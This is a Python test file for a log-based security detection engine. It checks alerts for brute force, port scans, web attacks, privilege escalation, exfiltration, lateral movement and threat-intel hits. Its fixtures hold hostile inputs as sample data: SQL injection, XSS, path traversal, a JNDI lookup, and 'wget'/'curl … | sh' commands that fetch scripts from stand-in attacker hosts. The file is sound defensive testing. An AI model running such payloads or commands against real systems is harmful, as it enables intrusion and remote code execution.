"""Deterministic rule tests using parsed events and real feature extraction."""

from __future__ import annotations

import json
from datetime import datetime, timedelta
from typing import Any

from sqlalchemy.orm import Session

from app.services.features import compute_features
from app.services.parsers import parse_events
from app.services.rules import (
    AlertDraft,
    build_entities,
    category_display,
    evaluate_rules,
    is_external_entity,
)
from app.services.threat_intel import load_indicator_map

T0 = datetime(2026, 3, 16, 9, 0, 0)


def at(seconds: int) -> str:
    return (T0 + timedelta(seconds=seconds)).strftime("%Y-%m-%dT%H:%M:%SZ")


def syslog_events(lines: list[str], fmt: str = "syslog") -> list[dict[str, Any]]:
    return parse_events("\n".join(lines), fmt=fmt, reference=T0)["events"]


def drafts_for(db: Session, events: list[dict[str, Any]]) -> list[AlertDraft]:
    return evaluate_rules(events, compute_features(events), load_indicator_map(db))


def categories(drafts: list[AlertDraft]) -> list[str]:
    return [draft.category for draft in drafts]


# ---------------------------------------------------------------------------
# Brute force & credential compromise
# ---------------------------------------------------------------------------
def _failed_login_lines(
    count: int,
    *,
    start: int = 0,
    spacing: int = 20,
    ip: str = "203.0.113.50",
    users: list[str] | None = None,
) -> list[str]:
    users = users or ["admin", "root", "deploy"]
    return [
        f"{at(start + index * spacing)} web-01 sshd[{2000 + index}]: Failed password for {users[index % len(users)]} "
        f"from {ip} port {50000 + index} ssh2"
        for index in range(count)
    ]


def test_brute_force_fires_once_when_threshold_is_crossed(db: Session) -> None:
    events = syslog_events(_failed_login_lines(8))
    drafts = drafts_for(db, events)
    brute = [draft for draft in drafts if draft.category == "brute_force"]
    assert len(brute) == 1
    draft = brute[0]
    assert draft.source == "rule"
    assert draft.severity == "high"
    assert draft.confidence == 0.90
    assert draft.reason == "failed_logins_5m >= 6"
    assert draft.technique_id == "T1110"
    assert "203.0.113.50" in draft.title
    # Raised on the sixth failure, not the eighth.
    assert draft.event_index == 5
    assert draft.title == "Credential brute force from 203.0.113.50"
    assert "6 failed authentication attempts" in draft.description


def test_five_failures_do_not_trigger_brute_force_rule(db: Session) -> None:
    events = syslog_events(_failed_login_lines(5))
    assert "brute_force" not in categories(drafts_for(db, events))


def test_spray_across_many_accounts_is_critical(db: Session) -> None:
    spray_users = ["admin", "root", "deploy", "ubuntu", "oracle", "postgres", "test", "backup"]
    events = syslog_events(_failed_login_lines(6, users=spray_users))
    brute = [draft for draft in drafts_for(db, events) if draft.category == "brute_force"]
    assert len(brute) == 1
    # Six distinct usernames in the window => password spraying, raised to critical.
    assert brute[0].severity == "critical"
    assert brute[0].title == "Password spraying from 203.0.113.50"
    assert "6 failed authentication attempts" in brute[0].description
    assert "6 account(s)" in brute[0].description


def test_repeated_attempts_against_few_accounts_stay_high(db: Session) -> None:
    users = ["admin", "root", "admin", "admin", "root", "admin", "root", "admin"]
    lines = [
        f"{at(index * 15)} web-01 sshd[2000]: Failed password for {user} from 203.0.113.50 port {50000 + index} ssh2"
        for index, user in enumerate(users)
    ]
    brute = [draft for draft in drafts_for(db, syslog_events(lines)) if draft.category == "brute_force"]
    assert len(brute) == 1
    assert brute[0].severity == "high"
    assert brute[0].title == "Credential brute force from 203.0.113.50"
    assert "2 account(s)" in brute[0].description


def test_credential_compromise_after_failures_uses_valid_accounts_technique(db: Session) -> None:
    lines = _failed_login_lines(6, start=0, spacing=20)
    lines.append(f"{at(150)} web-01 sshd[3000]: Accepted password for deploy from 203.0.113.50 port 51234 ssh2")
    events = syslog_events(lines)
    drafts = drafts_for(db, events)
    found = [draft for draft in drafts if draft.category == "brute_force"]
    assert [draft.reason for draft in found] == [
        "failed_logins_5m >= 6",
        "login_success_after_fail == 1",
    ]
    compromise = found[1]
    assert compromise.severity == "critical"
    assert compromise.confidence == 0.92
    assert compromise.technique_id == "T1078"
    assert "Credential compromise: deploy" in compromise.title
    assert "203.0.113.50" in compromise.description


def test_login_success_without_enough_failures_is_not_credential_compromise(db: Session) -> None:
    lines = _failed_login_lines(2)
    lines.append(f"{at(60)} web-01 sshd[3000]: Accepted password for deploy from 203.0.113.50 port 51234 ssh2")
    events = syslog_events(lines)
    assert drafts_for(db, events) == []


# ---------------------------------------------------------------------------
# Port scan
# ---------------------------------------------------------------------------
def _scan_lines(
    ports: list[int],
    *,
    spacing: int = 4,
    ip: str = "192.0.2.55",
    hosts: list[str] | None = None,
) -> list[str]:
    hosts = hosts or ["10.10.2.15"]
    return [
        f"{at(5 + index * spacing)} db-01 kernel: [UFW BLOCK] IN=eth0 OUT= MAC=00:16:3e:aa:bb:cc "
        f"SRC={ip} DST={hosts[index % len(hosts)]} PROTO=TCP SPT={41000 + index} DPT={port} WINDOW=1024 SYN"
        for index, port in enumerate(ports)
    ]


def test_port_scan_fires_once_from_twelve_distinct_ports(db: Session) -> None:
    ports = [21, 22, 23, 25, 53, 80, 110, 139, 143, 445, 1433, 3306, 3389, 5432, 6379, 8080]
    events = syslog_events(_scan_lines(ports))
    drafts = drafts_for(db, events)
    scans = [draft for draft in drafts if draft.category == "port_scan"]
    assert len(scans) == 1
    draft = scans[0]
    assert draft.severity == "medium"  # single destination host
    assert draft.confidence == 0.90
    assert draft.reason == "distinct_dest_ports_5m >= 12"
    assert draft.technique_id == "T1046"
    assert "12 distinct destination ports" in draft.description
    assert "1 host(s)" in draft.description
    assert draft.event_index == 11


def test_scanning_multiple_hosts_is_raised_to_high_severity(db: Session) -> None:
    hosts = ["10.10.2.15", "10.10.2.16", "10.10.2.17"]
    ports = [21, 22, 23, 25, 80, 110, 139, 143, 445, 1433, 3306, 3389]
    scans = [draft for draft in drafts_for(db, syslog_events(_scan_lines(ports, hosts=hosts))) if draft.category == "port_scan"]
    assert len(scans) == 1
    assert scans[0].severity == "high"
    assert "3 host(s)" in scans[0].description


def test_repeated_ports_do_not_count_as_a_scan(db: Session) -> None:
    events = syslog_events(_scan_lines([22, 80, 443, 445] * 5))
    assert "port_scan" not in categories(drafts_for(db, events))


# ---------------------------------------------------------------------------
# Web attacks
# ---------------------------------------------------------------------------
def _web_events(*messages: str, ip: str = "203.0.113.50") -> list[dict[str, Any]]:
    lines = [
        json.dumps(
            {
                "timestamp": at(10 + index * 10),
                "source_type": "web",
                "host": "web-01",
                "source_ip": ip,
                "dest_ip": "10.10.1.20",
                "dest_port": 443,
                "protocol": "https",
                "action": "web_request",
                "message": message,
            }
        )
        for index, message in enumerate(messages)
    ]
    return syslog_events(lines, fmt="json")


def test_web_attack_rule_labels_sql_injection(db: Session) -> None:
    events = _web_events("GET /catalog.php?id=7%27%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1 500")
    drafts = [draft for draft in drafts_for(db, events) if draft.category == "web_attack"]
    assert len(drafts) == 1
    draft = drafts[0]
    assert "SQL injection" in draft.title
    assert draft.severity == "high"
    assert draft.confidence == 0.80  # one signature family matched => web_attack_score 0.6
    assert draft.reason == "web_attack_score >= 0.6"
    assert draft.technique_id == "T1190"


def test_web_attack_confidence_is_higher_for_multiple_signature_families(db: Session) -> None:
    events = _web_events("GET /search?q=<script>alert(1)</script>'+UNION+SELECT+password+FROM+users--")
    drafts = [draft for draft in drafts_for(db, events) if draft.category == "web_attack"]
    assert len(drafts) == 1
    assert drafts[0].severity == "high"
    assert drafts[0].confidence == 0.90


def test_web_attack_rule_labels_other_payload_types(db: Session) -> None:
    cases = {
        "GET /search?q=<script>alert(document.cookie)</script>": "Cross-site scripting",
        "GET /../../etc/passwd": "Path traversal / local file inclusion",
        "GET /ping?host=127.0.0.1;wget+http://203.0.113.50/x.sh": "Command injection",
        "GET /login?user=${jndi:ldap://203.0.113.50/a}": "JNDI/LDAP injection",
        "GET /?tool=sqlmap/1.7": "Automated web scanning",
    }
    for message, label in cases.items():
        drafts = [draft for draft in drafts_for(db, _web_events(message)) if draft.category == "web_attack"]
        assert len(drafts) == 1, message
        assert label in drafts[0].title, (message, drafts[0].title)


def test_web_attack_rule_fires_once_per_source_destination_pair(db: Session) -> None:
    events = _web_events(
        "GET /catalog.php?id=1' UNION SELECT password FROM users--",
        "GET /catalog.php?id=2' OR '1'='1",
        "GET /catalog.php?id=3 UNION SELECT 1,2,3--",
    )
    drafts = [draft for draft in drafts_for(db, events) if draft.category == "web_attack"]
    assert len(drafts) == 1
    assert drafts[0].event_index == 0


def test_benign_web_traffic_does_not_raise_web_attack(db: Session) -> None:
    events = _web_events("GET /catalog.php?id=7 HTTP/1.1 200", "POST /admin/login.php HTTP/1.1 302")
    assert drafts_for(db, events) == []


# ---------------------------------------------------------------------------
# Privilege escalation
# ---------------------------------------------------------------------------
def test_privileged_suspicious_command_raises_privilege_escalation(db: Session) -> None:
    lines = [
        f"{at(30)} web-01 sudo: deploy : TTY=pts/0 ; PWD=/var/www/html ; USER=root ; "
        "COMMAND=/bin/bash -c 'chmod +x /tmp/.cache/kworker && /tmp/.cache/kworker --daemon'",
    ]
    events = syslog_events(lines)
    drafts = drafts_for(db, events)
    assert categories(drafts) == ["privilege_escalation"]
    draft = drafts[0]
    assert draft.severity == "high"
    assert draft.confidence == 0.88
    assert draft.reason == "privileged_action == 1 and suspicious_process_score >= 0.5"
    assert draft.title == "Privileged command execution on web-01 by deploy"
    assert draft.technique_id == "T1548"


def test_sudo_with_harmless_command_does_not_raise(db: Session) -> None:
    lines = [f"{at(30)} web-01 sudo: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/ls -la /var/log"]
    events = syslog_events(lines)
    # privileged_action is 1, but suspicious_process_score stays below 0.5.
    assert drafts_for(db, events) == []


def test_suspicious_command_without_sudo_is_mapped_to_command_execution(db: Session) -> None:
    content = json.dumps(
        {
            "timestamp": at(15),
            "host": "app-01",
            "user": "www-data",
            "process": "bash",
            "action": "process_start",
            "message": "bash -c 'curl http://203.0.113.200/p.sh | sh'",
        }
    )
    events = syslog_events([content], fmt="json")
    drafts = drafts_for(db, events)
    escalated = [draft for draft in drafts if draft.category == "privilege_escalation"]
    assert len(escalated) == 1
    assert escalated[0].technique_id == "T1059"
    assert escalated[0].tactic == "Execution"
    assert escalated[0].reason == "suspicious_process_score >= 1.0"
    assert escalated[0].title.startswith("Suspicious process execution")


# ---------------------------------------------------------------------------
# Data exfiltration
# ---------------------------------------------------------------------------
def _flow(seconds: int, **values: Any) -> dict[str, Any]:
    base: dict[str, Any] = {
        "timestamp": at(seconds),
        "source_type": "network",
        "host": "web-01",
        "source_ip": "10.10.1.20",
        "dest_ip": "203.0.113.200",
        "dest_port": 443,
        "protocol": "https",
        "action": "flow",
        "bytes_in": 0,
        "bytes_out": 0,
        "duration_sec": 0,
        "message": "TLS flow",
    }
    base.update(values)
    return base


def test_large_one_sided_transfer_raises_critical_exfiltration(db: Session) -> None:
    events = syslog_events(
        [json.dumps(_flow(30, bytes_in=2_500_000, bytes_out=940_000_000, duration_sec=540))], fmt="json"
    )
    drafts = drafts_for(db, events)
    exfil = [draft for draft in drafts if draft.category == "data_exfiltration"]
    assert len(exfil) == 1
    draft = exfil[0]
    assert draft.severity == "critical"
    assert draft.confidence == 0.93
    assert draft.reason == "bytes_out_mb >= 50 and out_in_ratio >= 3"
    assert draft.technique_id == "T1041"
    assert "940.0 MB" in draft.description
    assert "203.0.113.200" in draft.title


def test_small_upload_does_not_raise_exfiltration(db: Session) -> None:
    events = syslog_events([json.dumps(_flow(30, bytes_in=1_000_000, bytes_out=40_000_000))], fmt="json")
    assert "data_exfiltration" not in categories(drafts_for(db, events))


def test_balanced_large_transfer_does_not_raise_exfiltration(db: Session) -> None:
    events = syslog_events([json.dumps(_flow(30, bytes_in=60_000_000, bytes_out=100_000_000))], fmt="json")
    assert "data_exfiltration" not in categories(drafts_for(db, events))


# ---------------------------------------------------------------------------
# Lateral movement
# ---------------------------------------------------------------------------
def _login(seconds: int, user: str, host: str, ip: str = "10.10.2.15") -> str:
    return f"{at(seconds)} {host} sshd[2901]: Accepted publickey for {user} from {ip} port {40000 + seconds} ssh2"


def test_one_account_authenticating_to_three_hosts_triggers_lateral_movement(db: Session) -> None:
    events = syslog_events([_login(10, "svc_backup", "app-02"), _login(70, "svc_backup", "app-03"), _login(130, "svc_backup", "db-02")])
    drafts = drafts_for(db, events)
    lateral = [draft for draft in drafts if draft.category == "lateral_movement"]
    assert len(lateral) == 1
    draft = lateral[0]
    assert draft.severity == "high"
    assert draft.confidence == 0.86
    assert draft.reason == "successful logins by one account to >= 3 distinct hosts in 10 minutes"
    assert draft.event_index == 2
    assert "svc_backup" in draft.title
    assert "app-02, app-03, db-02" in draft.description
    assert draft.technique_id == "T1021"


def test_repeated_logins_to_the_same_host_do_not_count_as_lateral_movement(db: Session) -> None:
    events = syslog_events([_login(10, "svc_backup", "app-02"), _login(40, "svc_backup", "app-02"), _login(70, "svc_backup", "app-02")])
    assert "lateral_movement" not in categories(drafts_for(db, events))


def test_lateral_movement_respects_the_ten_minute_window(db: Session) -> None:
    # First login expires before the third host is reached => only two distinct hosts inside the window.
    events = syslog_events(
        [_login(0, "svc_backup", "app-02"), _login(300, "svc_backup", "app-03"), _login(620, "svc_backup", "db-02")]
    )
    assert "lateral_movement" not in categories(drafts_for(db, events))


def test_different_accounts_do_not_combine_into_lateral_movement(db: Session) -> None:
    events = syslog_events([_login(10, "alice", "app-02"), _login(40, "bob", "app-03"), _login(70, "carol", "db-02")])
    assert "lateral_movement" not in categories(drafts_for(db, events))


# ---------------------------------------------------------------------------
# Threat-intelligence hits
# ---------------------------------------------------------------------------
def test_threat_feed_domain_match_raises_intel_alert(db: Session) -> None:
    content = json.dumps(
        {
            "timestamp": at(20),
            "source_type": "web",
            "host": "ws-14",
            "source_ip": "10.10.3.44",
            "dest_ip": "203.0.113.200",
            "dest_port": 443,
            "action": "web_request",
            "message": "GET https://c2-sync.evil/api/v2/checkin HTTP/1.1",
        }
    )
    events = syslog_events([content], fmt="json")
    drafts = drafts_for(db, events)
    intel = [draft for draft in drafts if draft.source == "threat_intel"]
    assert len(intel) == 1
    draft = intel[0]
    assert draft.category == "malware_beacon"
    assert draft.severity == "critical"  # indicator confidence 97 >= 90
    assert draft.confidence == 0.97
    assert draft.reason == "indicator match (domain)"
    assert "c2-sync.evil" in draft.title
    indicator = draft.explanation["matched_indicator"]
    assert indicator["value"] == "c2-sync.evil"
    assert indicator["threat_type"] == "c2"
    assert indicator["source"] == "SentinelAI Synthetic Feed"
    assert "command-and-control" in indicator["tags"]


def test_threat_feed_ip_match_on_source_address(db: Session) -> None:
    events = syslog_events([_login(10, "svc_backup", "app-02", ip="203.0.113.45")])
    drafts = drafts_for(db, events)
    intel = [draft for draft in drafts if draft.source == "threat_intel"]
    assert [(draft.category, draft.severity) for draft in intel] == [("brute_force", "high")]
    assert intel[0].confidence == 0.88
    assert intel[0].reason == "indicator match (ip)"


def test_intel_alert_is_deduplicated_per_category_source_and_host(db: Session) -> None:
    messages = [
        json.dumps(
            {
                "timestamp": at(10 + index * 10),
                "source_type": "web",
                "host": "ws-14",
                "source_ip": "10.10.3.44",
                "dest_ip": "203.0.113.200",
                "dest_port": 443,
                "action": "web_request",
                "message": f"GET https://c2-sync.evil/checkin/{index} HTTP/1.1",
            }
        )
        for index in range(4)
    ]
    events = syslog_events(messages, fmt="json")
    intel = [draft for draft in drafts_for(db, events) if draft.source == "threat_intel"]
    assert len(intel) == 1
    assert intel[0].event_index == 0


def test_intel_alert_is_skipped_when_a_behavioural_rule_explains_the_same_event(db: Session) -> None:
    # Same event both transfers 100 MB outbound and references an exfiltration domain:
    # the deterministic rule draft wins and the intel hit for that event is skipped.
    content = json.dumps(
        _flow(
            30,
            bytes_in=1_000_000,
            bytes_out=100_000_000,
            message="HTTPS POST https://exfil-drop.bad/upload archive=finance.zip",
        )
    )
    events = syslog_events([content], fmt="json")
    drafts = drafts_for(db, events)
    exfil = [draft for draft in drafts if draft.category == "data_exfiltration"]
    assert [(draft.source, draft.reason) for draft in exfil] == [("rule", "bytes_out_mb >= 50 and out_in_ratio >= 3")]


def test_intel_hash_indicator_maps_to_malware_category(db: Session) -> None:
    content = json.dumps(
        {
            "timestamp": at(5),
            "host": "ws-21",
            "user": "amara.okafor",
            "action": "file_write",
            "message": "File dropped with SHA256 40a1512195aa135519f2ebf3025e411708405545a15698ebed0465c2b6e8156e in C:/temp",
        }
    )
    events = syslog_events([content], fmt="json")
    intel = [draft for draft in drafts_for(db, events) if draft.source == "threat_intel"]
    assert len(intel) == 1
    assert intel[0].category == "malware"
    assert intel[0].severity == "critical"
    assert intel[0].reason == "indicator match (sha256)"


def test_benign_flow_produces_no_rule_drafts(db: Session) -> None:
    events = syslog_events(
        [json.dumps(_flow(10, bytes_in=8_000_000, bytes_out=300_000, message="HTTPS GET https://portal.contoso.example/dashboard"))],
        fmt="json",
    )
    assert drafts_for(db, events) == []


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------
def test_build_entities_collects_graph_linkable_values() -> None:
    event = {
        "source_ip": "203.0.113.50",
        "dest_ip": "10.10.1.20",
        "host": "web-01",
        "user": "deploy",
        "message": "POST to c2-sync.evil api with 198.51.100.99",
    }
    entities = build_entities(event)
    assert entities["ips"] == ["203.0.113.50", "10.10.1.20"]
    assert entities["users"] == ["deploy"]
    assert entities["hosts"] == ["web-01"]
    assert entities["domains"] == ["c2-sync.evil"]


def test_build_entities_omits_missing_fields() -> None:
    entities = build_entities({"message": "nothing here"})
    assert entities == {"ips": [], "users": [], "hosts": [], "domains": []}


def test_category_display_and_external_entity_helpers() -> None:
    assert category_display("brute_force") == "Credential Attack"
    assert category_display("unknown_category") == "Unknown Category"
    assert is_external_entity("203.0.113.50") is True
    assert is_external_entity("10.10.1.20") is False
